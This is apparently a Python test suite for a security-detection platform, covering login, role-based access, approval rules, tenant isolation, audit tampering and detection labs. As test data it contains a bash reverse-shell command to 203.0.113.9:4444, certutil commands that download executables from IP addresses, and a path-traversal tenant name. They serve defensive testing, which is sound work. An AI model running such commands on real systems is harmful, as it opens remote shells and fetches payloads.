import sqlite3

from conftest import login

from blindspot import config, db, security


def test_health_and_auth(client):
    assert client.get("/api/health").json()["engine"] is True
    assert client.get("/api/dashboard").status_code == 401
    h = login(client, "muhammad")
    me = client.get("/api/auth/me", headers=h).json()
    assert me["role"] == "owner" and me["tenant"] == "telecom-demo"
    bad = client.post("/api/auth/login", json={"tenant": "telecom-demo", "username": "muhammad", "password": "wrong-password"})
    assert bad.status_code == 401
    assert client.post("/api/auth/login", json={"tenant": "../etc", "username": "x", "password": "y"}).status_code == 401


def test_lockout(client):
    for _ in range(config.MAX_FAILED_LOGINS):
        client.post("/api/auth/login", json={"tenant": "telecom-demo", "username": "analyst", "password": "nope-nope-1"})
    r = client.post("/api/auth/login", json={"tenant": "telecom-demo", "username": "analyst", "password": "Blindspot!2026"})
    assert r.status_code == 423


def test_rbac(client):
    a = login(client, "analyst")
    assert client.get("/api/dashboard", headers=a).status_code == 200
    rid = client.get("/api/rules", headers=a).json()[0]["id"]
    assert client.post(f"/api/rules/{rid}/fix", headers=a).status_code == 403
    assert client.post("/api/simulate", json={}, headers=a).status_code == 403
    assert client.get("/api/audit", headers=a).status_code == 403
    assert client.get("/api/audit", headers=login(client, "auditor")).status_code == 200


def test_fix_flow_with_four_eyes(client):
    eng, t2 = login(client, "engineer"), login(client, "t2")
    rules = client.get("/api/rules", headers=eng).json()
    rule = next(r for r in rules if r["title"] == "Encoded PowerShell Command")
    assert rule["verdict"] == "weak"
    prop = client.post(f"/api/rules/{rule['id']}/fix", headers=eng).json()
    assert prop["approval_id"] and prop["after"]["overall"] > prop["before"]["overall"]
    # duplicate proposal refused
    assert client.post(f"/api/rules/{rule['id']}/fix", headers=eng).status_code == 400
    # the requester cannot approve (engineer lacks the permission anyway; owner requesting is blocked by four-eyes)
    assert client.post(f"/api/approvals/{prop['approval_id']}/decide", json={"decision": "approve"}, headers=eng).status_code == 403
    ok = client.post(f"/api/approvals/{prop['approval_id']}/decide", json={"decision": "approve", "note": "lgtm"}, headers=t2)
    assert ok.status_code == 200, ok.text
    after = client.get(f"/api/rules/{rule['id']}", headers=t2).json()
    assert after["version"] == 2 and after["latest_report"]["verdict"] == "strong"
    assert client.post(f"/api/approvals/{prop['approval_id']}/decide", json={"decision": "approve"}, headers=t2).status_code == 400


def test_owner_cannot_self_approve(client):
    own = login(client, "muhammad")
    rid = next(r["id"] for r in client.get("/api/rules", headers=own).json() if r["title"] == "Scheduled Task Created")
    prop = client.post(f"/api/rules/{rid}/fix", headers=own).json()
    r = client.post(f"/api/approvals/{prop['approval_id']}/decide", json={"decision": "approve"}, headers=own)
    assert r.status_code == 403 and "four-eyes" in r.json()["error"]


def test_t1_triage_and_no_autonomous_actions(client):
    eng, t2 = login(client, "engineer"), login(client, "t2")
    res = client.post("/api/simulate", json={"scenario": "apt-intrusion", "benign": 300}, headers=eng).json()
    assert res["alerts"] >= 4 and res["escalated"] >= 3
    alerts = client.get("/api/alerts", headers=t2).json()
    top = client.get(f"/api/alerts/{alerts[0]['id']}", headers=t2).json()
    tri = top["triage"]["agents"]
    assert top["host"] in ("ws-017", "core-mme-01")
    assert tri["decision"]["autonomous_execution"] is False
    assert tri["severity"]["factors"] and top["triage"]["narrative"]["ar"]
    assert len(tri["correlation"]["kill_chain"]) >= 2 or top["host"] == "core-mme-01"
    acts = client.get("/api/approvals?status=pending", headers=t2).json()
    ra = [a for a in acts if a["kind"] == "response_action"]
    assert ra and all(a["requested_by"] == "agent:t1" for a in ra)
    d = client.post(f"/api/approvals/{ra[0]['id']}/decide", json={"decision": "approve"}, headers=t2).json()
    assert d["execution"] == "authorized_for_operator"
    assert config.AUTONOMOUS_ACTIONS_ENABLED is False
    # T2 confirms a false positive → tuning notification
    r = client.post(f"/api/alerts/{alerts[-1]['id']}/review", json={"disposition": "false_positive"}, headers=t2)
    assert r.status_code == 200
    assert any(n["kind"] == "tuning" for n in client.get("/api/notifications", headers=t2).json())


def test_ingest_raw_ndjson_and_metering(client):
    eng = login(client, "engineer")
    body = '{"Computer":"hss-01","User":"deploy","Image":"/usr/bin/bash","CommandLine":"bash -i >& /dev/tcp/203.0.113.9/4444 0>&1"}\n' \
           '{"Computer":"hss-01","User":"oss","Image":"/usr/bin/ls","CommandLine":"ls -la"}\n'
    r = client.post("/api/ingest/raw", content=body, headers={**eng, "Content-Type": "text/plain"})
    assert r.status_code == 200 and r.json()["alerts"] == 1
    assert client.post("/api/ingest/raw", content="not json", headers={**eng, "Content-Type": "text/plain"}).status_code == 400
    dash = client.get("/api/dashboard", headers=eng).json()
    assert dash["usage"]["events"] == 2


def test_tenant_isolation(client, data_dir):
    security.create_tenant("bank-two", "Bank Two", "banking")
    security.create_user("bank-two", "boss", "Another!Pass2026", "owner")
    h2 = login(client, "boss", tenant="bank-two", password="Another!Pass2026")
    assert client.get("/api/rules", headers=h2).json() == []
    h1 = login(client, "muhammad")
    rid = client.get("/api/rules", headers=h1).json()[0]["id"]
    assert client.get(f"/api/rules/{rid}", headers=h2).status_code == 404
    assert (data_dir / "tenants" / "bank-two.db").exists() and (data_dir / "tenants" / "telecom-demo.db").exists()


def test_audit_chain_detects_tampering(client, data_dir):
    aud = login(client, "auditor")
    assert client.get("/api/audit/verify", headers=aud).json()["ok"] is True
    con = sqlite3.connect(data_dir / "tenants" / "telecom-demo.db")
    con.execute("UPDATE audit SET actor='user:intruder' WHERE seq=3")
    con.commit()
    con.close()
    v = client.get("/api/audit/verify", headers=aud).json()
    assert v["ok"] is False and v["broken_at"] == 3


def test_totp(client):
    h = login(client, "analyst")
    enr = client.post("/api/auth/totp/enroll", json={"password": "Blindspot!2026"}, headers=h).json()
    code = security.totp_code(enr["secret"])
    assert client.post("/api/auth/totp/verify", json={"code": code}, headers=h).status_code == 200
    r = client.post("/api/auth/login", json={"tenant": "telecom-demo", "username": "analyst", "password": "Blindspot!2026"})
    assert r.status_code == 401 and r.json()["error"] == "mfa_required"
    r = client.post("/api/auth/login", json={"tenant": "telecom-demo", "username": "analyst", "password": "Blindspot!2026",
                                             "totp": security.totp_code(enr["secret"])})
    assert r.status_code == 200


def test_llm_settings_and_offline_fallback(client):
    from blindspot import config
    own = login(client, "muhammad")
    assert client.put("/api/settings/llm", json={"provider": "openai", "base_url": "http://127.0.0.1:9"}, headers=own).status_code == 400
    config.LLM_ALLOW_PRIVATE = True  # on-prem mode: local endpoint allowed, unreachable → judge must still work
    r = client.put("/api/settings/llm", json={"provider": "openai", "model": "x", "base_url": "http://127.0.0.1:9", "api_key": "sk-test-1234567890"},
                   headers=own).json()
    assert r["api_key"].startswith("sk-t") and "1234567890" not in r["api_key"]
    rid = client.get("/api/rules", headers=own).json()[0]["id"]
    rep = client.post(f"/api/rules/{rid}/judge", headers=own).json()  # unreachable LLM must not break judging
    assert rep["agents"]["llm_review"]["status"] == "skipped"
    assert client.put("/api/settings/llm", json={"provider": "evil"}, headers=own).status_code == 400


def test_continuous_validation_and_bad_rule(client):
    eng = login(client, "engineer")
    assert client.post("/api/validation/run", headers=eng).json()["rules"] == 11
    bad = client.post("/api/rules", json={"yaml": "title: t\ndetection:\n  s: {A|nosuchmod: 1}\n  condition: s\n"}, headers=eng)
    assert bad.status_code == 422 and "nosuchmod" in bad.json()["error"]
    page = client.get("/")
    assert page.status_code == 200 and "BLINDSPOT" in page.text


def test_chinese_openai_compatible_presets(client):
    """DeepSeek / MiMo presets speak the OpenAI chat-completions protocol."""
    import http.server, json as _j, threading
    seen = {}

    class H(http.server.BaseHTTPRequestHandler):
        def do_POST(self):
            seen["path"] = self.path
            seen["auth"] = self.headers.get("Authorization")
            seen["body"] = _j.loads(self.rfile.read(int(self.headers["Content-Length"])))
            out = _j.dumps({"choices": [{"message": {"content": "1. tighten the rule"}}]}).encode()
            self.send_response(200); self.send_header("Content-Type", "application/json"); self.end_headers(); self.wfile.write(out)

        def log_message(self, *a):
            pass

    from blindspot import config
    config.LLM_ALLOW_PRIVATE = True  # the mock provider runs on loopback
    srv = http.server.HTTPServer(("127.0.0.1", 0), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    own = login(client, "muhammad")
    rid = client.get("/api/rules", headers=own).json()[0]["id"]
    for prov, model in (("deepseek", "deepseek-flash"), ("mimo", "mimo-v2.5-pro")):
        client.put("/api/settings/llm", json={"provider": prov, "base_url": f"http://127.0.0.1:{srv.server_port}",
                                              "api_key": "sk-cn-test-123456"}, headers=own)
        rep = client.post(f"/api/rules/{rid}/judge", headers=own).json()
        assert rep["agents"]["llm_review"]["status"] == "info"
        assert seen["path"] == "/chat/completions" and seen["body"]["model"] == model
        assert seen["auth"] == "Bearer sk-cn-test-123456"
    srv.shutdown()


def test_labs_solve_train_and_learn(client):
    """A real-style lab the rule misses: solve reports it, AutoFix learns from the TRAIN lab,
    and the held-out TEST lab measures the gain honestly."""
    eng, t2 = login(client, "engineer"), login(client, "t2")
    sysmon = "Microsoft-Windows-Sysmon/Operational"

    def pc(cmd, host, image="C:\\Windows\\System32\\certutil.exe"):
        # evtx-JSON dump shape, normalized by the platform
        return {"Event": {"System": {"EventID": 1, "Channel": sysmon, "Computer": host},
                          "EventData": {"Image": image, "CommandLine": cmd, "ParentImage": "C:\\Windows\\System32\\cmd.exe",
                                        "User": "LAB\\user"}}}
    train = [pc("certutil.exe -split -f -URL http://10.9.9.9/x.exe x.exe", "lab-01")]
    test = [pc("certutil -f -split -url https://10.9.9.10/y.exe y.exe", "lab-02")]
    benign = [pc("certutil -hashfile C:\\iso\\a.iso SHA256", "lab-01")]
    r = client.post("/api/labs", json={"name": "certutil -URL download", "day": 1, "split": "train", "techniques": ["T1105"],
                                       "malicious": train, "benign": benign}, headers=eng).json()
    assert r["malicious"] == 1 and r["detected"] == 0 and r["false_positives"] == 0
    r2 = client.post("/api/labs", json={"name": "certutil -url holdout", "day": 2, "split": "test", "techniques": ["T1105"],
                                        "malicious": test}, headers=eng).json()
    assert r2["detected"] == 0
    rid = next(x["id"] for x in client.get("/api/rules", headers=eng).json() if x["title"] == "Certutil Download")
    rep = client.post(f"/api/rules/{rid}/judge", headers=eng).json()
    assert rep["agents"]["labs"]["metrics"]["lab_events"] == 1 and rep["agents"]["labs"]["score"] == 0
    prop = client.post(f"/api/rules/{rid}/fix", headers=eng).json()
    assert prop["approval_id"] and prop["after_report"] if "after_report" in prop else prop["approval_id"]
    assert client.post(f"/api/approvals/{prop['approval_id']}/decide", json={"decision": "approve"}, headers=t2).status_code == 200
    after = client.post("/api/labs/solve-all", headers=eng).json()
    days = {d["day"]: d for d in after["days"]}
    assert days[1]["train_now_pct"] == 100.0 and days[1]["train_first_pct"] == 0.0
    assert days[2]["test_now_pct"] == 100.0          # learned on train, generalized to the held-out lab
    assert after["overall"]["test"]["pct"] == 100.0
    raw = client.post("/api/labs/raw?name=mixed&technique=T1105&day=3&label=mixed&split=test",
                      content='{"_label":"benign","Image":"/usr/bin/ls","CommandLine":"ls"}\n{"_label":"malicious","Image":"C:\\\\a\\\\certutil.exe","CommandLine":"certutil -urlcache -f http://x/a a"}',
                      headers={**eng, "Content-Type": "text/plain"}).json()
    assert raw["malicious"] == 1 and raw["benign"] == 1
